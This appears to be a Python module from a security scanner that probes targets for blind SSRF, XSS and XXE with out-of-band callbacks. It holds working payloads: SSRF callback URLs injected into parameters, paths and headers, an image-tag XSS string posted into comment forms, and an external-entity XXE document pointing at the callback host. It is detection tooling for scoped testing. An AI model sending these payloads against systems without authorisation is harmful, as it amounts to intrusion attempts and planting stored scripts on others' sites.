"""OOB-based blind SSRF / XSS / XXE detection (CyberStrike / Burp Collaborator pattern)."""

from __future__ import annotations

from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

from app.logging_config import get_logger
from app.oob.client import register_oob_session, wait_for_interactions
from app.scanners.http_client import ScopedHttpClient
from app.scanners.types import ScanFinding

logger = get_logger(__name__)

# Expanded SSRF / redirect / fetch entry-point catalog
SSRF_PARAM_NAMES = frozenset(
    {
        "url",
        "uri",
        "redirect",
        "redirect_uri",
        "redirect_url",
        "return",
        "returnurl",
        "return_url",
        "next",
        "dest",
        "destination",
        "target",
        "path",
        "file",
        "filepath",
        "filename",
        "src",
        "source",
        "href",
        "link",
        "feed",
        "host",
        "hostname",
        "domain",
        "site",
        "page",
        "callback",
        "callback_url",
        "webhook",
        "webhook_url",
        "endpoint",
        "proxy",
        "fetch",
        "load",
        "img",
        "image",
        "avatar",
        "icon",
        "pdf",
        "document",
        "doc",
        "xml",
        "xslt",
        "data",
        "u",
        "r",
        "continue",
        "goto",
        "out",
        "view",
        "open",
        "window",
        "ref",
        "reference",
    }
)

XSS_PARAM_NAMES = frozenset(
    {"q", "search", "query", "name", "s", "keyword", "term", "text", "msg", "message", "comment"}
)

XXE_PARAM_NAMES = frozenset({"xml", "data", "body", "content", "payload", "soap", "request", "doc"})

# Header injection surfaces that sometimes trigger SSRF (referer/webhook style)
SSRF_HEADERS = ("X-Forwarded-Host", "X-Original-URL", "X-Rewrite-URL", "Referer")


def _xxe_payload(oob_url: str) -> str:
    return (
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "' + oob_url + '">]>'
        "<foo>&xxe;</foo>"
    )


async def run_oob_phase(
    http: ScopedHttpClient,
    base_url: str,
    endpoints: list,
) -> list[ScanFinding]:
    findings: list[ScanFinding] = []
    session = await register_oob_session()
    if not session:
        logger.warning("oob_register_unavailable")
        return [
            ScanFinding(
                title="OOB server unavailable",
                category="oob",
                severity="info",
                description="Could not register Interactsh session — skip blind OOB tests.",
                evidence={
                    "hint": "Check network or configure OOB_SERVERS in .env",
                    "diagnostic": True,
                },
                confirmed=False,
                diagnostic=True,
            )
        ]

    oob_url = session.url("ssrf")
    oob_xss = session.url("xss")
    oob_xxe = session.url("xxe")

    tested = 0
    catalog_hits: list[dict] = []

    for ep in endpoints[:40]:
        url = getattr(ep, "url", "") or ""
        if not url:
            continue
        parsed = urlparse(url)
        qs = parse_qs(parsed.query)
        method = (getattr(ep, "method", "GET") or "GET").upper()
        params = dict(getattr(ep, "parameters", None) or {})

        # Query SSRF params
        ssrf_params = [p for p in qs if p.lower() in SSRF_PARAM_NAMES]
        # Also match params from crawler metadata
        for p in params:
            if p.lower() in SSRF_PARAM_NAMES and p not in ssrf_params:
                ssrf_params.append(p)

        for pname in ssrf_params[:3]:
            tqs = dict(qs)
            tqs[pname] = [oob_url]
            test_url = urlunparse(parsed._replace(query=urlencode(tqs, doseq=True)))
            try:
                await http.get(test_url)
                tested += 1
                catalog_hits.append({"kind": "ssrf_query", "param": pname, "url": test_url[:120]})
            except Exception:
                pass

            # POST body SSRF
            if method == "POST" or pname in params:
                body = dict(params)
                body[pname] = oob_url
                try:
                    await http.post(url, data=body)
                    tested += 1
                    catalog_hits.append({"kind": "ssrf_post", "param": pname, "url": url[:120]})
                except Exception:
                    pass

        # Blind XSS (query)
        for pname in list(qs.keys())[:5]:
            if pname.lower() not in XSS_PARAM_NAMES:
                continue
            tqs = dict(qs)
            tqs[pname] = [f'"><img src={oob_xss}>']
            test_url = urlunparse(parsed._replace(query=urlencode(tqs, doseq=True)))
            try:
                await http.get(test_url)
                tested += 1
                catalog_hits.append({"kind": "blind_xss", "param": pname, "url": test_url[:120]})
            except Exception:
                pass

        # Blind XSS via write-like forms (guestbook / comment) — stored+OOB pattern
        for form in (getattr(ep, "forms", None) or [])[:2]:
            fields = form.get("fields") or form.get("inputs") or []
            action = form.get("action") or url
            data: dict[str, str] = {}
            wrote = False
            for f in fields:
                name = f.get("name") or ""
                if not name or "clear" in name.lower():
                    continue
                nl = name.lower()
                if any(h in nl for h in ("message", "comment", "body", "content", "txtname", "name")):
                    data[name] = f'"><img src={oob_xss}>'
                    wrote = True
                elif (f.get("type") or "").lower() == "submit" and "sign" in nl:
                    data[name] = f.get("value") or "Sign"
                elif (f.get("type") or "").lower() == "hidden":
                    data[name] = f.get("value") or ""
                else:
                    data[name] = f.get("value") or "wa"
            if wrote and action:
                try:
                    await http.post(action, data=data)
                    tested += 1
                    catalog_hits.append({"kind": "blind_xss_form", "url": str(action)[:120]})
                except Exception:
                    pass

        # XXE via XML-ish params / Content-Type
        xxe_params = [p for p in list(qs.keys()) + list(params.keys()) if p.lower() in XXE_PARAM_NAMES]
        for pname in xxe_params[:2]:
            xxe_body = {pname: _xxe_payload(oob_xxe)}
            try:
                await http.post(url or base_url, data=xxe_body)
                tested += 1
                catalog_hits.append({"kind": "xxe_post", "param": pname, "url": (url or base_url)[:120]})
            except Exception:
                pass

    # Path-guess SSRF entry points even without discovered params
    guess_paths = (
        "/fetch?url=",
        "/proxy?url=",
        "/api/fetch?url=",
        "/api/proxy?url=",
        "/redirect?url=",
        "/link?url=",
        "/load?url=",
        "/preview?url=",
        "/webhook?url=",
        "/avatar?url=",
        "/image?src=",
        "/api/v1/fetch?url=",
    )
    root = base_url.rstrip("/")
    for path in guess_paths:
        try:
            await http.get(root + path + oob_url)
            tested += 1
            catalog_hits.append({"kind": "ssrf_path_guess", "path": path})
        except Exception:
            pass

    # Header-based OOB (limited)
    for hdr in SSRF_HEADERS:
        try:
            await http.get(base_url, headers={hdr: oob_url})
            tested += 1
            catalog_hits.append({"kind": "ssrf_header", "header": hdr})
        except Exception:
            pass

    interactions = await wait_for_interactions(session, wait_seconds=16.0)
    if interactions:
        for i, inter in enumerate(interactions[:8]):
            findings.append(
                ScanFinding(
                    title=f"OOB interaction detected (#{i + 1})",
                    category="oob",
                    severity="high",
                    description=(
                        "Out-of-band callback received — likely blind SSRF, XSS, or XXE. "
                        "Verify manually with Collaborator-style correlation."
                    ),
                    evidence={
                        "oob_subdomain": session.subdomain,
                        "interaction": {
                            k: str(v)[:500]
                            for k, v in inter.items()
                            if k in ("protocol", "remote-address", "raw-request", "timestamp")
                        },
                        "tests_sent": tested,
                        "catalog_sample": catalog_hits[:12],
                        "confirmed": True,
                    },
                    reproduction_steps=[
                        f"Payload referenced: {oob_url}",
                        "Check OOB poll for full raw request",
                    ],
                    confirmed=True,
                )
            )
    else:
        findings.append(
            ScanFinding(
                title="OOB phase completed — no callbacks",
                category="oob",
                severity="info",
                description=(
                    f"Sent {tested} OOB payloads across SSRF/XSS/XXE entry catalog; "
                    "no interaction within timeout."
                ),
                evidence={
                    "oob_subdomain": session.subdomain,
                    "tests_sent": tested,
                    "catalog_kinds": sorted({c.get("kind") for c in catalog_hits}),
                    "catalog_sample": catalog_hits[:15],
                },
                confirmed=True,
            )
        )

    return findings
